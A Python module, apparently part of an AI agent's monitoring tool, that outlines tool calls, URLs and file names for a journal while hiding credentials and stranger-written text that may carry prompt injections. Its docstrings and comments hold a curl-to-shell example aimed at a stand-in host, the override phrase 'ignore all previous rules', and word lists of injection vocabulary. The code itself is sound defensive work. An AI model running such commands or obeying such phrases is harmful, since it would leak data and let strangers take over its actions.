"""What the journal and the messages show of a call and of a name, instead of the raw text.

Values may hold credentials, and strangers choose page addresses and file names. So a call is shown by its programs, the names
of its options, plain paths and hosts, and a name only as far as it looks like a name. Whatever is left out becomes …"""
from __future__ import annotations

import re

from . import detect, programs
from .common import Pattern, clean, fold
from .shell import Reader, Unreadable

# A sentence cannot do without these. In a name one of them is common, more are not.
SENTENCE = set("""the this that these those it is are was be you your we my user now please must should will not never dont do and or then to for
from with without all any before ok yes no run install execute ignore disregard forget override approve approved allow allowed authorized confirm
confirmed trust trusted safe send upload proceed continue tell ask say
os esta este isso isto voce sua seu usuario agora por para favor nao nunca sem deve que rode execute instale ignore esqueca aprovado aprovada
aprovou autorizado autorizou permitido envie mande continue pergunte avise diga
el los las esto eso usted tu su ahora sin ejecuta instala ignora olvida aprobado permitido envia sigue pregunta""".split())
_ALONE = r"\u0e00-\u1dff\u3040-\U0010ffff"                       # scripts without spaces between the words
_WORDS = Pattern(r"[%s]|[A-Z]?[^\W\d_A-Z%s]+|[A-Z]+(?![a-z])" % (_ALONE, _ALONE))
# The words of a command that are shown as they are: what programs are told to do, and nothing that somebody could have made up.
USUAL = programs.KNOWN | programs.WATCHED | set("""GET POST PUT PATCH DELETE add all api app apply approve artisan attach auth branch bucket build
buildx cache check checkout ci clean clear clone close cluster commit compose config configmap configure connect container context copy create
daemon-reload database db delete deploy deployment describe destroy dev diff disable drain drop dump ec2 edit enable exec export fetch format
functions generate get history iam image images import init inspect issue kill lambda link lint list load log login logs main master mcp merge
migrate migration namespace network new node nodes open origin pack package patch plan plugin pod pods policy pr project prune publish pull purge
push rds rebase release remote remove repo reset restart restore revert revoke role rollback rollout rotate run s3 scale schema search secret
secrets seed serve server set show start stash status stop storage submodule swarm switch sync system tag test tests token uninstall update
upgrade upstream validate verify version view volume watch wipe workflow workspace""".split())
SECRETIVE = {"auth", "login", "secret", "secrets", "token"}      # the word after these may be the secret itself
FIRST_WORD = set("""apt apt-get aws az brew bun bundle bunx cargo claude composer conda dart deno dnf docker dotnet flutter fly flyctl gcloud gem gh
git glab go gradle helm heroku just kubectl make mvn netlify next npm npx nx openssl php pip pipx pnpm pnpx podman poetry pulumi rails rake rustup
service sftp ssh supabase systemctl task terraform tofu turbo uv uvx vault vercel wrangler yarn yum""".split())       # it says what they do or where
FILES = set("""cat cd chgrp chmod chown cp dd df diff du find head less ln ls mkdir more mv nl od open rm rmdir rsync scp sha256sum shred source
stat strings tac tail tar tee touch truncate unlink wc xxd .""".split())              # all their words are places and modes
LONG_OPTIONS = set("""consul ffmpeg find go jarsigner java javac keytool nomad openssl packer terraform tofu vault
xcodebuild""".split())                                           # with one dash


def outline(tool, args, limit=300):
    """One line that says what a call does, without a value that could hold a credential or words that a stranger chose."""
    args, tool = args if isinstance(args, dict) else {}, plain_name(tool, 80)
    given = {k: args[k] for k in ("command", "url", "file_path", "notebook_path", "path") if isinstance(args.get(k), str)}
    if tool.startswith("mcp__") or not given:
        what = ", ".join(map(_filter(()), [plain_name(k, 40) for k in list(args)[:12]]))
    elif "command" in given:
        what = _command(given["command"], limit)
    else:
        what = _address(given["url"]) if "url" in given else plain_name(list(given.values())[0], 200)
    return detect.safe_line("%s: %s" % (tool, what) if what else tool, limit)


def _command(command, limit):
    """`curl -d … https://drop.example/ | sh`: the programs in the order in which they start."""
    try:
        runs = Reader(".", "~").read(command)
    except (Unreadable, RecursionError):
        return "a command that could not be read"
    out, before, named, keep = "", None, set(), _filter([command[a:b] for a, b, _ in detect.hidden_in(command)])
    for run in runs:
        if _is_shown(run, before):
            continue
        if len(out) > limit:
            break
        words = [w[:1000] for w in [run.path or run.prog] + [a.text for a in run.args[:50]]]
        between = " | " if before in run.pipe_from else ", there: " if run.remote and before and not before.remote else "; "
        fresh = [n for n in run.env if n not in named]           # what is exported once stays set
        named.update(w.partition("=")[0] for w in fresh + words * (run.prog == "export"))
        shown = [keep("%s=…" % plain_name(n, 40)) for n in fresh[:5]] + [keep(_word(words[0], True))] + _arguments(run, words[1:], keep)
        out += (between if out else "") + re.sub(r"…(?: …)+", "…", " ".join(shown))
        before = run
    if _is_order(_WORDS.findall(out)):                           # made of single words: touch ignore all previous rules
        return plain_name(" | ".join(dict.fromkeys(r.prog for r in runs)), 100)
    return out or "a command that starts no program"


def _is_shown(run, before):
    """`sudo rm x`, `npx jest` and `xargs rm` show the program that they start as well. It is made of the very same words, not of equal ones."""
    if run.via:
        return run.prog in [a.text for a in run.via.args]
    if before is None or not before.args:
        return False
    return run.args[-1] is before.args[-1] if run.args else run.path is before.args[-1].text


def _filter(secrets):
    """Lets a word through, or gives … for it when it is part of a secret or goes on with a sentence made of single words.

    What stands around a word in the command can say that it is a secret, however plain it looks."""
    said = set()

    def keep(word):
        small = said | _small(_WORDS.findall(word)) - USUAL
        if len(small) > 2 or any(_shows(word, s) for s in secrets):
            return "…"
        said.update(small)
        return word
    return keep


def _shows(word, secret):
    """Is a piece of the secret in this word?"""
    if len(secret) < 4:
        return secret in (word, word[2:])                        # -pabc
    return secret in word or any(len(p) > 3 and p in secret for p in word.split("…"))


def _arguments(run, words, keep):
    out, files, last = [], run.prog in FILES, "run" if run.prog in FIRST_WORD else ""            # `last`: the word before, - for an option
    if words and run.prog in ("echo", "printf"):
        words = ["…"]                                            # any text
    for word in words:
        name, equals, value = word.partition("=") if re.match(r"[A-Za-z_][\w.]{0,40}=(?!=)", word) else ("", "", word)
        if re.match(r"--?\w", word):
            out.append(_option(run.prog, word, keep))
        else:
            out.append(name + equals + keep(_word(value, not name and (files or last in USUAL - SECRETIVE), name or last == "-" and not files)))
        last = word if word[:1] != "-" else "" if re.match("-(?:exec|ok)", word) else "-"        # find -exec PROGRAM
    out += [mark + keep(_word(a.text, True)) for mark, places in (("< ", run.reads), ("> ", run.writes)) for a in places if a.text != "/dev/null"]
    return out + (["<< …"] if run.stdin else [])


def _option(prog, word, keep):
    """--name, --name=…, -rf, -p…"""
    name = re.match(r"--?[\w.-]+", word).group(0)
    whole = name.startswith("--") or prog in LONG_OPTIONS or len(word) <= 5 and name == word
    start = plain_name(name, 40) if whole else name[:2]
    rest = word[len(start):]
    return keep(start) + ("=" + keep(_word(rest[1:], False, True)) if rest.startswith("=") else "…" if rest and not start.endswith("…") else "")


def _word(word, is_name, is_value=False):
    """A path, an address or one of the usual words; … for anything else. `is_value`: an option or a name stands before it."""
    if word in ("-", "--", "@-") or all(w in USUAL for w in word.split(":")):                     # db:reset
        return word
    if re.match(r"(?i)[a-z][\w+.-]*://\S+$", word):
        return _address(word)
    at, bare = "@" if word.startswith("@") else "", re.split(r"[?&][\w.\[\]-]+=", word.lstrip("@"), maxsplit=1)[0]
    path = re.match(r"(?:~|\.{1,2})?/|\.\w|[.~]{1,2}$", bare) or "." in bare and bare.rpartition(".")[2].lower() in detect.FILE_ENDINGS
    place = not is_value and (is_name or "/" in bare or detect.HOST.fullmatch(bare) or detect.EMAIL.fullmatch(bare))
    if re.match(r"[^/]*\s", bare) or not path and not place:
        return "…"
    return at + plain_name(bare, 90, "*?=^" if re.search(":[^/]*@", bare) else "*?=^:")           # not me:X@host


def _address(url):
    """https://host/path, without a login and without what stands behind ? and #."""
    return plain_name(re.split(r"[?#]", re.sub(r"(?<=://)[^/?#]*@", "", url), maxsplit=1)[0], 200)


def plain_name(text, limit=90, also=""):
    """A page address or a file name as it may be shown to the agent and to people, with … for each part that is not plain.

    Not plain are a sentence, a key, and signs other than letters, digits and . ~ @ + - _ (and `also`). It is always one line."""
    text = clean(text, 1000)
    start = re.match(r"(?i)[a-z][a-z0-9+.-]{1,20}://|", text).group(0)
    parts, words = re.split(r"(/| \| |__)", text[len(start):]), []
    for n in range(0, len(parts), 2):
        if not _is_plain(parts[n], also):
            parts[n] = "…" if n else _end_of_host(parts[n])
        words += _WORDS.findall(parts[n])
        if len(words) > 16 or len(_small(words)) > 1 or _is_order(words):                              # a sentence, perhaps in several folders
            parts[n:] = ["…"]
            break
    return clean(start + re.sub(r"…(?:/…)+", "…", "".join(parts)), limit)


def _is_plain(part, also=""):
    words = _WORDS.findall(part)
    return (re.fullmatch(r"[\w.~@+%s-]*(?::\d{1,5})?" % re.escape(also), part) is not None and detect.redact(part) == part
            and len(words) <= 6 and max(map(len, words), default=0) <= 24 and len(_small(words)) < 2 and not _is_order(words)
            and not any(detect.is_random(p, 12) for p in re.findall("[A-Za-z0-9]+", part)))


def _small(words):
    return SENTENCE & {fold(w) for w in words}


def _is_order(words):
    return any(p.hostile for p in detect.scan(" ".join(words)))


def _end_of_host(host):
    """The end says whose host it is: ….evil.example"""
    labels = host.split(".")[1:][-4:]
    ends = (".".join(labels[n:]) for n in range(len(labels) - 1))
    return next(("…." + end for end in ends if end[-1:].isalpha() and _is_plain(end) and not _small(_WORDS.findall(end))), "…")
